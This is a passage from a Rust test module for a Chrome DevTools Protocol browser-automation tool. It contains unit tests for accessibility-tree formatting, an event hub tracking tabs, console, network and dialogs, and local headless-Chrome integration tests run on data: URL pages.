        assert!(encoded.starts_with('"') && encoded.ends_with('"'));
    }

    #[test]
    fn js_str_normal_selector() {
        assert_eq!(js_str("#login-btn"), "\"#login-btn\"");
    }

    // ── CDP evaluate IIFE-wrapping tests ──────────────────────────────────
    // Verifies the has_return_statement predicate that decides IIFE wrapping.

    #[test]
    fn cdp_evaluate_no_wrap_for_bare_expression() {
        assert!(!has_return_statement("document.title"));
    }

    #[test]
    fn cdp_evaluate_wrap_for_top_level_return() {
        assert!(has_return_statement(
            "let items = document.querySelectorAll('li'); return items.length;"
        ));
    }

    #[test]
    fn cdp_evaluate_no_wrap_for_callback_return() {
        assert!(!has_return_statement("[1,2,3].map((x) => x * 2).length"));
    }

    #[test]
    fn format_ax_tree_prunes_ignored_and_generic_wrappers() {
        let nodes = vec![
            serde_json::json!({
                "nodeId": "1",
                "ignored": false,
                "role": { "value": "RootWebArea" },
                "name": { "value": "Demo Page" },
                "childIds": ["2", 3]
            }),
            serde_json::json!({
                "nodeId": "2",
                "ignored": false,
                "role": { "value": "generic" },
                "childIds": ["4"]
            }),
            serde_json::json!({
                "nodeId": 3,
                "ignored": true,
                "role": { "value": "button" },
                "name": { "value": "Hidden" }
            }),
            serde_json::json!({
                "nodeId": "4",
                "ignored": false,
                "role": { "value": "heading" },
                "name": { "value": "Welcome" },
                "properties": [
                    { "name": "level", "value": { "value": 1 } },
                    { "name": "focused", "value": { "value": true } }
                ]
            }),
        ];

        let rendered = format_ax_tree(&nodes);
        assert_eq!(
            rendered,
            "[RootWebArea] \"Demo Page\"\n  [heading] \"Welcome\" level=1 (focused)\n"
        );
    }

    #[test]
    fn format_ax_tree_handles_empty_nodes() {
        assert_eq!(format_ax_tree(&[]), "(empty accessibility tree)");
    }

    #[test]
    fn format_ax_tree_truncates_over_max_lines() {
        let total_headings = MAX_AX_TREE_LINES + 5;
        let mut nodes: Vec<serde_json::Value> = Vec::with_capacity(total_headings + 1);
        for i in 1..=(total_headings + 1) {
            let child_ids = if i < total_headings + 1 {
                serde_json::json!([i + 1])
            } else {
                serde_json::json!([])
            };
            nodes.push(serde_json::json!({
                "nodeId": i,
                "role": { "value": if i == 1 { "RootWebArea" } else { "heading" } },
                "name": { "value": format!("H{i}") },
                "childIds": child_ids
            }));
        }

        let rendered = format_ax_tree(&nodes);
        let lines: Vec<&str> = rendered.lines().collect();
        assert_eq!(lines.len(), MAX_AX_TREE_LINES + 1); // capped lines + marker
        assert!(lines[0].starts_with("[RootWebArea]"));
        assert!(
            lines[MAX_AX_TREE_LINES - 1]
                .trim_start()
                .starts_with("[heading]")
        );
        assert!(lines[MAX_AX_TREE_LINES].contains("truncated"));
    }

    #[test]
    fn format_ax_tree_finds_root_by_parent_id_when_nodes_unordered() {
        let nodes = vec![
            serde_json::json!({
                "nodeId": 2,
                "parentId": 1,
                "role": { "value": "button" },
                "name": { "value": "OK" }
            }),
            serde_json::json!({
                "nodeId": 1,
                "role": { "value": "RootWebArea" },
                "name": { "value": "Root" },
                "childIds": [2]
            }),
        ];

        assert_eq!(
            format_ax_tree(&nodes),
            "[RootWebArea] \"Root\"\n  [button] \"OK\"\n"
        );
    }

    // ── CDP integration tests ─────────────────────────────────────────────
    // Requires Chrome installed.

    #[test]
    fn human_delay_within_range() {
        for _ in 0..100 {
            let d = human_delay(100, 300);
            assert!(d >= Duration::from_millis(100), "got {:?}", d);
            assert!(d <= Duration::from_millis(300), "got {:?}", d);
        }
    }

    #[test]
    fn human_delay_zero_range_returns_min() {
        let d = human_delay(250, 250);
        assert_eq!(d, Duration::from_millis(250));
    }

    #[test]
    fn jitter_px_within_bounds() {
        for _ in 0..100 {
            let j = jitter_px(8.0);
            assert!((-8.0..=8.0).contains(&j), "got {j}");
        }
    }

    #[test]
    fn random_window_size_returns_known_value() {
        let valid = ["1366,768", "1440,900", "1536,864", "1920,1080"];
        for _ in 0..50 {
            let s = random_window_size();
            assert!(valid.contains(&s), "unexpected size: {s}");
        }
    }

    #[tokio::test]
    async fn cdp_backend_full_lifecycle() {
        let chrome = find_chrome_binary()
            .expect("Chrome not found. Set CHROME_BIN=/path/to/chrome or install google-chrome.");

        // Pick a random available port.
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        drop(listener);

        // Spawn Chrome with CDP enabled.
        let mut chrome_proc = tokio::process::Command::new(&chrome)
            .arg("--headless")
            .arg(format!("--remote-debugging-port={port}"))
            .arg("--no-sandbox")
            .arg("--disable-gpu")
            .arg("--window-size=1280,720")
            .arg("about:blank")
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("Failed to spawn Chrome");

        // Wait for the CDP endpoint to be ready.
        let targets_url = format!("http://127.0.0.1:{port}/json");
        let mut ready = false;
        for _ in 0..50 {
            if reqwest::get(&targets_url)
                .await
                .map(|r| r.status().is_success())
                .unwrap_or(false)
            {
                ready = true;
                break;
            }
            tokio::time::sleep(Duration::from_millis(200)).await;
        }
        assert!(ready, "CDP endpoint not ready within 10s");

        // Connect via the registry's CDP entry point — this hits the
        // "attach to an already-running Chrome" fast path.
        let session = BrowserRegistry::connect_cdp(port, "/tmp/archon-cdp-attach-test")
            .await
            .expect("connect_cdp failed");

        // Navigate to a data URL (no network needed).
        let page = "data:text/html,<html><head><title>CDP Test Page</title></head><body><h1>Hello CDP</h1><p id='para'>Test paragraph text</p><div class='card'><button id='btn' aria-label='Dismiss card'>Click me</button><span id='ad-marker'>Promoted</span></div><input id='inp' type='text' value='initial'></body></html>";
        session.goto(page).await.expect("goto failed");

        // title
        let title = session.title().await.expect("title failed");
        assert!(title.contains("CDP Test Page"), "title: {title}");

        // current_url
        let current = session.current_url().await.expect("current_url failed");
        assert!(current.starts_with("data:"), "url: {current}");

        // read_page_text
        let text = session
            .read_page_text()
            .await
            .expect("read_page_text failed");
        assert!(text.contains("Hello CDP"), "page text: {text}");
        assert!(text.contains("Test paragraph text"), "page text: {text}");

        // read_selector_text
        let para = session
            .read_selector_text("#para", Duration::from_secs(3))
            .await
            .expect("read_selector_text failed");
        assert_eq!(para.trim(), "Test paragraph text");

        // evaluate
        let val = session.evaluate("2 + 3").await.expect("evaluate failed");
        assert_eq!(val, serde_json::json!(5));

        // get_outer_html + extract_from_html
        let html = session
            .get_outer_html()
            .await
            .expect("get_outer_html failed");
        assert!(
            html.contains("Hello CDP"),
            "outerHTML should contain page content"
        );
        let extracted = extract_from_html(&html, "h1").expect("extract failed");
        assert_eq!(extracted["count"], 1);
        assert_eq!(extracted["items"][0]["text"], "Hello CDP");

        // list_interactive_elements (page has <button id='btn'> and <input id='inp'>)
        let elements = session
            .list_interactive_elements(10, None, None)
            .await
            .expect("list_interactive_elements failed");
        assert!(
            !elements.is_empty(),
            "page has <button> and <input>; should not be empty"
        );
        let inp = elements.iter().find(|e| e["id"] == "inp");
        assert!(inp.is_some(), "input#inp should be in the list");
        assert_eq!(inp.unwrap()["suggested_selector"], "#inp");
        let btn = elements.iter().find(|e| e["id"] == "btn");
        assert!(btn.is_some(), "button#btn should be in the list");
        assert_eq!(btn.unwrap()["tag"], "button");
        assert_eq!(btn.unwrap()["aria_label"], "Dismiss card");

        // find with text filter & scope
        let filtered = session
            .list_interactive_elements(10, Some("dismiss"), Some(".card"))
            .await
            .expect("filtered find failed");
        assert_eq!(filtered.len(), 1);
        assert_eq!(filtered[0]["id"], "btn");

        // locate by natural-language description
        let located = session
            .locate_elements("dismiss card", None, 5)
            .await
            .expect("locate_elements failed");
        assert!(!located.is_empty(), "locate should match button#btn");
        assert_eq!(located[0]["selector"], "#btn");

        // hover_target by label + scope
        session
            .hover_target(
                ElementTarget::Label {
                    label: "Dismiss card",
                    scope: Some(".card"),
                },
                Duration::from_secs(3),
            )
            .await
            .expect("hover_target failed");

        // press_key
        session
            .press_key(
                "Escape",
                Some(ElementTarget::Selector {
                    selector: "#inp",
                    scope: None,
                }),
                Duration::from_secs(3),
            )
            .await
            .expect("press_key failed");

        // wait_for_selector diagnostics: a valid-but-missing selector waits then
        // reports "not found" with the interactive-element menu attached.
        let missing_err = session
            .wait_for_selector("#definitely-not-here", Duration::from_millis(500))
            .await
            .expect_err("should not find a missing element");
        let missing_msg = missing_err.to_string();
        assert!(missing_msg.contains("not found within"));
        assert!(missing_msg.contains("Available interactive elements"));
        assert!(
            missing_msg.contains("#btn"),
            "menu should list the page's <button id='btn'>"
        );

        // wait_for_selector diagnostics: an *invalid* CSS selector fails with a
        // distinct "Invalid CSS selector" message, not a raw CDP SyntaxError.
        let invalid_err = session
            .wait_for_selector("input[value=Google Search]", Duration::from_millis(500))
            .await
            .expect_err("should reject an invalid CSS selector");
        let invalid_msg = invalid_err.to_string();
        assert!(invalid_msg.contains("Invalid CSS selector"));
        assert!(!invalid_msg.contains("not found within"));

        // type_target (clear + type)
        session
            .type_target(
                ElementTarget::Selector {
                    selector: "#inp",
                    scope: None,
                },
                "hello world",
                true,
                Duration::from_secs(3),
            )
            .await
            .expect("type_target failed");
        let inp_val = session
            .evaluate("document.querySelector('#inp').value")
            .await
            .expect("read input value failed");
        assert_eq!(inp_val, serde_json::json!("hello world"));

        // remove_target walking up 1 ancestor to remove .card via label
        let removed_msg = session
            .remove_target(
                ElementTarget::Label {
                    label: "Dismiss card",
                    scope: None,
                },
                1,
                false,
                Duration::from_secs(3),
            )
            .await
            .expect("remove_target failed");
        assert!(removed_msg.contains("Removed <div>"), "got: {removed_msg}");
        let card_still_there = session
            .evaluate("document.querySelector('.card') !== null")
            .await
            .expect("eval card check failed");
        assert_eq!(card_still_there, serde_json::json!(false));

        // screenshot (viewport)
        let png = session
            .screenshot(None, false)
            .await
            .expect("screenshot failed");
        assert!(png.len() > 1000, "PNG too small: {} bytes", png.len());
        assert!(
            png.starts_with(&[0x89, 0x50, 0x4E, 0x47]),
            "screenshot is not a PNG"
        );

        // screenshot (element)
        let el_png = session
            .screenshot(Some("h1"), false)
            .await
            .expect("element screenshot failed");
        assert!(
            el_png.len() > 100,
            "element PNG too small: {} bytes",
            el_png.len()
        );

        // is_alive
        assert!(session.is_alive().await, "session should be alive");

        // label
        let label = session.label();
        assert!(
            label.contains("CDP"),
            "label should mention CDP, got: {label}"
        );

        // close (should NOT kill Chrome)
        session.close().await.expect("close failed");

        // Verify Chrome is still running (CDP close doesn't kill the browser).
        let still_up = reqwest::get(&targets_url)
            .await
            .map(|r| r.status().is_success())
            .unwrap_or(false);
        assert!(still_up, "Chrome should still be running after CDP close");

        // Cleanup: kill the spawned Chrome.
        chrome_proc.kill().await.ok();
        chrome_proc.wait().await.ok();
    }

    // ── BrowserEventHub unit tests ────────────────────────────────────────

    #[test]
    fn browser_args_event_hub_actions_and_params() {
        let ev: BrowserArgs = serde_json::from_str(
            r#"{"action":"events","category":"focus","since":10,"limit":25,"text":"reddit"}"#,
        )
        .unwrap();
        assert!(matches!(ev.action, BrowserAction::Events));
        assert_eq!(ev.category.as_deref(), Some("focus"));
        assert_eq!(ev.since, Some(10));
        assert_eq!(ev.limit, Some(25));
        assert_eq!(ev.text.as_deref(), Some("reddit"));
        assert!(!ev.reset);

        let con: BrowserArgs = serde_json::from_str(
            r#"{"action":"console","category":"error","all":true,"reset":true}"#,
        )
        .unwrap();
        assert!(matches!(con.action, BrowserAction::Console));
        assert_eq!(con.category.as_deref(), Some("error"));
        assert!(con.all);
        assert!(con.reset);

        let net: BrowserArgs =
            serde_json::from_str(r#"{"action":"network","category":"failed","text":"api"}"#)
                .unwrap();
        assert!(matches!(net.action, BrowserAction::Network));
        assert_eq!(net.category.as_deref(), Some("failed"));
        assert_eq!(net.text.as_deref(), Some("api"));

        let idle: BrowserArgs =
            serde_json::from_str(r#"{"action":"wait_idle","idle_ms":300,"wait_secs":8}"#).unwrap();
        assert!(matches!(idle.action, BrowserAction::WaitIdle));
        assert_eq!(idle.idle_ms, Some(300));
        assert_eq!(idle.wait_secs, Some(8));

        let dlg: BrowserArgs =
            serde_json::from_str(r#"{"action":"dialog","dialog_action":"accept","text":"hello"}"#)
                .unwrap();
        assert!(matches!(dlg.action, BrowserAction::Dialog));
        assert_eq!(dlg.dialog_action, Some(DialogAction::Accept));
        assert_eq!(dlg.text.as_deref(), Some("hello"));

        let mut map = serde_json::Map::new();
        assert_eq!(Tool::positional_keys("events", &map), &["action"]);
        assert_eq!(Tool::positional_keys("wait_idle", &map), &["action"]);
        map.insert("action".into(), serde_json::json!("dialog"));
        assert_eq!(
            Tool::positional_keys("accept", &map),
            &["dialog_action", "text"]
        );
        map.insert("action".into(), serde_json::json!("console"));
        assert_eq!(Tool::positional_keys("error", &map), &["category", "text"]);
    }

    #[test]
    fn hub_state_tracks_targets_and_focus_transitions() {
        let mut st = HubState::new();
        let pages = vec![
            PageTarget {
                id: "TAB_A".into(),
                title: "Sheets".into(),
                url: "https://docs.google.com/spreadsheets".into(),
                ws_url: "ws://127.0.0.1:9222/devtools/page/TAB_A".into(),
            },
            PageTarget {
                id: "TAB_B".into(),
                title: "Reddit".into(),
                url: "https://www.reddit.com/".into(),
                ws_url: "ws://127.0.0.1:9222/devtools/page/TAB_B".into(),
            },
        ];

        // Target creation emits AttachTarget effects.
        let eff_a = st.process_event(
            None,
            "Target.targetCreated",
            &serde_json::json!({
                "targetInfo": { "targetId": "TAB_A", "type": "page", "title": "Sheets", "url": "https://docs.google.com/spreadsheets" }
            }),
        );
        assert!(eff_a.iter().any(
            |e| matches!(e, HubSideEffect::AttachTarget { target_id, .. } if target_id == "TAB_A")
        ));

        let eff_b = st.process_event(
            None,
            "Target.targetCreated",
            &serde_json::json!({
                "targetInfo": { "targetId": "TAB_B", "type": "page", "title": "Reddit", "url": "https://www.reddit.com/" }
            }),
        );
        assert!(eff_b.iter().any(
            |e| matches!(e, HubSideEffect::AttachTarget { target_id, .. } if target_id == "TAB_B")
        ));

        st.session_to_target.insert("S_A".into(), "TAB_A".into());
        st.target_to_session.insert("TAB_A".into(), "S_A".into());
        st.session_to_target.insert("S_B".into(), "TAB_B".into());
        st.target_to_session.insert("TAB_B".into(), "S_B".into());

        // TAB_B becomes visible & focused (even though TAB_A is pages[0]).
        let payload_b = serde_json::json!({
            "state": "visible",
            "focused": true,
            "reason": "visibilitychange",
            "url": "https://www.reddit.com/",
            "title": "Reddit"
        })
        .to_string();
        st.process_event(
            Some("S_B"),
            "Runtime.bindingCalled",
            &serde_json::json!({ "name": "__archonVisibility", "payload": payload_b }),
        );
        assert_eq!(
            pick_active_target_id(&pages, &st.targets, st.active_target_id.as_deref()),
            Some("TAB_B")
        );

        // User switches back to TAB_A (TAB_B hidden, TAB_A visible).
        let payload_b_hide = serde_json::json!({
            "state": "hidden",
            "focused": false,
            "reason": "visibilitychange",
        })
        .to_string();
        st.process_event(
            Some("S_B"),
            "Runtime.bindingCalled",
            &serde_json::json!({ "name": "__archonVisibility", "payload": payload_b_hide }),
        );
        let payload_a_show = serde_json::json!({
            "state": "visible",
            "focused": false,
            "reason": "visibilitychange",
            "url": "https://docs.google.com/spreadsheets",
            "title": "Google Sheets"
        })
        .to_string();
        st.process_event(
            Some("S_A"),
            "Runtime.bindingCalled",
            &serde_json::json!({ "name": "__archonVisibility", "payload": payload_a_show }),
        );
        assert_eq!(
            pick_active_target_id(&pages, &st.targets, st.active_target_id.as_deref()),
            Some("TAB_A")
        );

        // Destroying TAB_A removes it cleanly.
        st.process_event(
            None,
            "Target.targetDestroyed",
            &serde_json::json!({ "targetId": "TAB_A" }),
        );
        assert!(!st.targets.contains_key("TAB_A"));
        assert!(!st.target_to_session.contains_key("TAB_A"));
    }

    #[test]
    fn hub_state_captures_console_and_exceptions() {
        let mut st = HubState::new();
        st.session_to_target.insert("S1".into(), "T1".into());
        st.target_to_session.insert("T1".into(), "S1".into());

        st.process_event(
            Some("S1"),
            "Runtime.consoleAPICalled",
            &serde_json::json!({
                "type": "error",
                "args": [
                    { "type": "string", "value": "Failed to load:" },
                    { "type": "number", "value": 404 }
                ],
                "stackTrace": {
                    "callFrames": [{ "url": "https://example.com/app.js", "lineNumber": 41 }]
                }
            }),
        );
        st.process_event(
            Some("S1"),
            "Runtime.exceptionThrown",
            &serde_json::json!({
                "exceptionDetails": {
                    "text": "Uncaught",
                    "url": "https://example.com/app.js",
                    "lineNumber": 9,
                    "exception": { "description": "TypeError: x is undefined" }
                }
            }),
        );

        assert_eq!(st.console.len(), 2);
        assert_eq!(st.console[0].level, "error");
        assert_eq!(st.console[0].message, "Failed to load: 404");
        assert_eq!(st.console[0].line, Some(42));
        assert_eq!(st.console[1].level, "exception");
        assert_eq!(st.console[1].message, "TypeError: x is undefined");
        assert_eq!(st.console[1].line, Some(10));
        assert_eq!(st.events.len(), 2);
    }

    #[test]
    fn hub_state_tracks_network_lifecycle_and_idle_blocking() {
        let mut st = HubState::new();
        st.session_to_target.insert("S1".into(), "T1".into());

        // Start an XHR and a WebSocket.
        st.process_event(
            Some("S1"),
            "Network.requestWillBeSent",
            &serde_json::json!({
                "requestId": "R1",
                "type": "XHR",
                "request": { "url": "https://api.example.com/data", "method": "GET" }
            }),
        );
        st.process_event(
            Some("S1"),
            "Network.requestWillBeSent",
            &serde_json::json!({
                "requestId": "R_WS",
                "type": "WebSocket",
                "request": { "url": "wss://api.example.com/live", "method": "GET" }
            }),
        );

        let now = Instant::now();
        let blocking: Vec<_> = st
            .in_flight
            .values()
            .filter(|r| is_idle_blocking_request(r, now))
            .collect();
        assert_eq!(blocking.len(), 1);
        assert_eq!(blocking[0].url, "https://api.example.com/data");

        // Receive 500 response then complete.
        st.process_event(
            Some("S1"),
            "Network.responseReceived",
            &serde_json::json!({
                "requestId": "R1",
                "response": { "status": 500, "mimeType": "application/json", "url": "https://api.example.com/data" }
            }),
        );
        st.process_event(
            Some("S1"),
            "Network.loadingFinished",
            &serde_json::json!({ "requestId": "R1", "encodedDataLength": 128.0 }),
        );
        assert!(!st.in_flight.contains_key("T1:R1"));
        assert_eq!(st.network.len(), 1);
        assert_eq!(st.network[0].status, Some(500));
        assert_eq!(st.network[0].state, "completed");
        assert!(st.events.iter().any(|e| e.event == "network_http_error"));

        // Failed request.
        st.process_event(
            Some("S1"),
            "Network.requestWillBeSent",
            &serde_json::json!({
                "requestId": "R2",
                "type": "Fetch",
                "request": { "url": "https://api.example.com/fail", "method": "POST" }
            }),
        );
        st.process_event(
            Some("S1"),
            "Network.loadingFailed",
            &serde_json::json!({ "requestId": "R2", "errorText": "net::ERR_FAILED", "canceled": false }),
        );
        assert_eq!(st.network.len(), 2);
        assert_eq!(st.network[1].state, "failed");
        assert_eq!(st.network[1].error_text.as_deref(), Some("net::ERR_FAILED"));
        assert!(st.events.iter().any(|e| e.event == "network_failed"));
    }

    #[test]
    fn hub_state_dialog_manual_and_auto_policies() {
        let mut st = HubState::new();
        st.session_to_target.insert("S1".into(), "T1".into());

        // Manual policy: records dialog, emits no AutoHandleDialog.
        let eff_manual = st.process_event(
            Some("S1"),
            "Page.javascriptDialogOpening",
            &serde_json::json!({
                "type": "confirm",
                "message": "Delete item?",
                "url": "https://example.com"
            }),
        );
        assert!(st.pending_dialogs.contains_key("T1"));
        assert!(
            !eff_manual
                .iter()
                .any(|e| matches!(e, HubSideEffect::AutoHandleDialog { .. }))
        );

        st.process_event(
            Some("S1"),
            "Page.javascriptDialogClosed",
            &serde_json::json!({ "result": false }),
        );
        assert!(!st.pending_dialogs.contains_key("T1"));

        // AutoAccept policy: emits AutoHandleDialog(accept = true).
        st.dialog_policy = DialogPolicy::AutoAccept;
        let eff_auto = st.process_event(
            Some("S1"),
            "Page.javascriptDialogOpening",
            &serde_json::json!({
                "type": "prompt",
                "message": "Enter name",
                "defaultPrompt": "Archon",
                "url": "https://example.com"
            }),
        );
        assert!(eff_auto.iter().any(|e| matches!(
            e,
            HubSideEffect::AutoHandleDialog {
                session_id,
                accept: true,
                prompt_text: Some(p)
            } if session_id == "S1" && p == "Archon"
        )));
    }

    #[test]
    fn hub_state_tracks_browser_downloads() {
        let mut st = HubState::new();
        st.process_event(
            None,
            "Browser.downloadWillBegin",
            &serde_json::json!({
                "guid": "dl-1",
                "url": "https://example.com/file.pdf",
                "suggestedFilename": "file.pdf"
            }),
        );
        assert_eq!(st.downloads.get("dl-1").unwrap().state, "inProgress");

        st.process_event(
            None,
            "Browser.downloadProgress",
            &serde_json::json!({
                "guid": "dl-1",
                "state": "completed",
                "receivedBytes": 2048.0,
                "totalBytes": 2048.0
            }),
        );
        let dl = st.downloads.get("dl-1").unwrap();
        assert_eq!(dl.state, "completed");
        assert_eq!(dl.received_bytes, 2048.0);
        assert_eq!(
            st.events
                .iter()
                .filter(|e| e.category == "download")
                .count(),
            2
        );
    }

    #[tokio::test]
    async fn cdp_event_hub_end_to_end() {
        let chrome = find_chrome_binary()
            .expect("Chrome not found. Set CHROME_BIN=/path/to/chrome or install google-chrome.");

        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        drop(listener);

        let mut chrome_proc = tokio::process::Command::new(&chrome)
            .arg("--headless")
            .arg(format!("--remote-debugging-port={port}"))
            .arg("--no-sandbox")
            .arg("--disable-gpu")
            .arg("--window-size=1280,720")
            .arg("about:blank")
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("Failed to spawn Chrome");

        let targets_url = format!("http://127.0.0.1:{port}/json");
        let mut ready = false;
        for _ in 0..50 {
            if reqwest::get(&targets_url)
                .await
                .map(|r| r.status().is_success())
                .unwrap_or(false)
            {
                ready = true;
                break;
            }
            sleep(Duration::from_millis(200)).await;
        }
        assert!(ready, "CDP endpoint not ready within 10s");

        let hub = BrowserEventHub::connect(port)
            .await
            .expect("BrowserEventHub::connect failed");
        assert!(hub.is_connected());

        let pages = list_page_targets(port)
            .await
            .expect("list_page_targets failed");
        assert!(!pages.is_empty());
        let first_id = pages[0].id.clone();

        // Connect page session to trigger console output & uncaught exception.
        let session = CdpSession::connect_target(&pages[0])
            .await
            .expect("connect_target failed");
        session
            .goto("data:text/html,<title>Hub Test 1</title><script>console.log('hub-hello'); console.error('hub-boom'); setTimeout(() => { throw new Error('hub-uncaught'); }, 20);</script>")
            .await
            .expect("goto failed");

        // Give events a moment to stream in.
        sleep(Duration::from_millis(250)).await;

        let console_entries = hub.query_console(Some(&first_id), None, None, 50);
        assert!(
            console_entries
                .iter()
                .any(|c| c.message.contains("hub-hello")),
            "expected console.log in {console_entries:?}"
        );
        assert!(
            console_entries
                .iter()
                .any(|c| c.level == "error" && c.message.contains("hub-boom")),
            "expected console.error in {console_entries:?}"
        );
        assert!(
            console_entries
                .iter()
                .any(|c| c.level == "exception" && c.message.contains("hub-uncaught")),
            "expected uncaught exception in {console_entries:?}"
        );

        // wait_for_idle should settle promptly on a quiet page.
        let idle = hub
            .wait_for_idle(
                &first_id,
                Duration::from_millis(150),
                Duration::from_secs(3),
            )
            .await;
        assert!(idle.settled, "expected page to settle: {idle:?}");
        assert_eq!(idle.remaining_in_flight, 0);

        // Open a second tab via browser-level CDP and verify automatic target discovery.
        let created = hub
            .send_cmd(
                None,
                "Target.createTarget",
                serde_json::json!({ "url": "data:text/html,<title>Hub Test 2</title><h1>Tab Two</h1>" }),
            )
            .await
            .expect("Target.createTarget failed");
        let second_id = created["targetId"]
            .as_str()
            .expect("targetId in createTarget")
            .to_string();

        sleep(Duration::from_millis(300)).await;

        let pages2 = list_page_targets(port).await.expect("list_page_targets 2");
        assert!(pages2.iter().any(|p| p.id == second_id));

        // Activate second tab and ensure hub tracks it.
        hub.send_cmd(
            None,
            "Target.activateTarget",
            serde_json::json!({ "targetId": second_id }),
        )
        .await
        .expect("Target.activateTarget failed");
        sleep(Duration::from_millis(250)).await;

        let resolved = hub
            .resolve_active_target(&pages2, None)
            .await
            .expect("resolve_active_target failed");
        assert_eq!(
            resolved.id, second_id,
            "hub should follow activated second tab"
        );

        // Trigger a JS alert() on the second tab (non-blocking via setTimeout) and handle it via the hub.
        let session2 = CdpSession::connect_target(resolved)
            .await
            .expect("connect_target 2");
        let _ = session2
            .evaluate("setTimeout(() => alert('hello-dialog'), 10); 'scheduled'")
            .await
            .expect("schedule alert failed");

        let mut saw_dialog = false;
        for _ in 0..20 {
            if hub.has_pending_dialog(&second_id) {
                saw_dialog = true;
                break;
            }
            sleep(Duration::from_millis(50)).await;
        }
        assert!(
            saw_dialog,
            "hub should have detected opening JS alert dialog"
        );

        let handled = hub
            .handle_dialog(Some(&second_id), true, None)
            .await
            .expect("handle_dialog failed");
        assert!(handled.contains("Accepted alert dialog"), "got: {handled}");
        assert!(!hub.has_pending_dialog(&second_id));

        // Auto-accept policy handles a confirm() dialog automatically.
        hub.set_dialog_policy(DialogPolicy::AutoAccept);
        let confirm_val = session2
            .evaluate("confirm('auto-ok?')")
            .await
            .expect("auto-accepted confirm should not hang");
        assert_eq!(confirm_val, serde_json::json!(true));

        hub.close();
        assert!(!hub.is_connected());
        chrome_proc.kill().await.ok();
        chrome_proc.wait().await.ok();
    }
}
